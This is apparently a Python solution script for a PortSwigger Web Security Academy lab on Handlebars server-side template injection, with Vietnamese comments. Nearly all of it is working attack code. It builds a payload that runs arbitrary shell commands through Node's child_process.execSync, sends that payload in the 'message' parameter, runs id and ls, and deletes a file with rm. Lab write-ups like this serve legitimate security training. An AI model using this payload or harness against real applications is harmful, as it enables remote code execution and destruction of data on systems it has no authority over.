# python server_side_template_injection_solution_4.py -t https://0a7c006a03e0f7378019a8f600a90043.web-security-academy.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import urllib.parse


class ServerSideTemplateInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def send_request_get(self, url, headers=None, follow_redirects=False):
        response = self.session.get(url=url, headers=headers, follow_redirects=follow_redirects)
        return response

    def build_payload(self, command):
        """Tạo payload Handlebars để thực thi lệnh và trả về kết quả."""
        payload = (
            '{{#with "s" as |string|}}'
            '{{#with "e"}}'
            '{{#with split as |conslist|}}'
            '{{this.pop}}'
            '{{this.push (lookup string.sub "constructor")}}'
            '{{this.pop}}'
            '{{#with string.split as |codelist|}}'
            '{{this.pop}}'
            f'{{{{this.push "return require(\'child_process\').execSync(\'{command}\').toString();"}}}}'
            '{{this.pop}}'
            '{{#each conslist}}'
            '{{#with (string.sub.apply 0 codelist)}}'
            '{{this}}'
            '{{/with}}'
            '{{/each}}'
            '{{/with}}'
            '{{/with}}'
            '{{/with}}'
            '{{/with}}'
        )
        return payload

    def exploit(self, command):
        """Gửi payload và trả về nội dung phản hồi."""
        payload = self.build_payload(command)
        encoded = urllib.parse.quote(payload, safe='')
        url = f"{self.url}/?message={encoded}"
        print(f"[*] Executing: {command}")
        res = self.send_request_get(url, follow_redirects=True)
        return res.text

    def extract_output(self, html):
        """Trích xuất kết quả lệnh từ HTML trả về (nằm trong thẻ div sau ecoms-pageheader)."""
        # Kết quả lệnh nằm giữa <div>e2[object Object]... và </div>
        match = re.search(r'<div>(.*?)</div>', html, re.DOTALL)
        if match:
            raw = match.group(1)
            # Loại bỏ các sản phẩm phụ của payload
            raw = re.sub(r'e2\[object Object\]', '', raw)
            raw = re.sub(r'function Function\(\) \{ \[native code\] \}', '', raw)
            raw = re.sub(r'2\[object Object\]', '', raw)
            # Giải mã HTML entity
            import html as html_lib
            return html_lib.unescape(raw).strip()
        return ""


def main():
    parser = argparse.ArgumentParser(description="Lab: Server-side template injection in an unknown language with a documented exploit")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = ServerSideTemplateInjectionExploit(
        args.target,
        args.proxy
    )

    # Step 1: Xác nhận SSTI bằng id
    print("\n[*] STEP 1: Execute 'id'")
    html = exploit_bot.exploit("id")
    output = exploit_bot.extract_output(html)
    print(f"[+] Output: {output}")

    # Step 2: Liệt kê file bằng ls -lia
    print("\n[*] STEP 2: Execute 'ls -lia'")
    html = exploit_bot.exploit("ls -lia")
    output = exploit_bot.extract_output(html)
    print(f"[+] Output: {output}")

    # Step 3: Xóa file morale.txt
    print("\n[*] STEP 3: Execute 'rm /home/carlos/morale.txt'")
    html = exploit_bot.exploit("rm /home/carlos/morale.txt")
    # rm không có output, chỉ cần gửi là đủ

    # Step 4: Kiểm tra lab đã giải quyết chưa
    print("\n[*] STEP 4: Check if lab is solved")
    res_home = exploit_bot.session.get(f"{exploit_bot.url}/", follow_redirects=True)
    if "Congratulations, you solved the lab!" in res_home.text:
        print("[*] Solved lab!")
    else:
        print("[-] Lab not solved yet. Check manually.")


if __name__ == "__main__":
    main()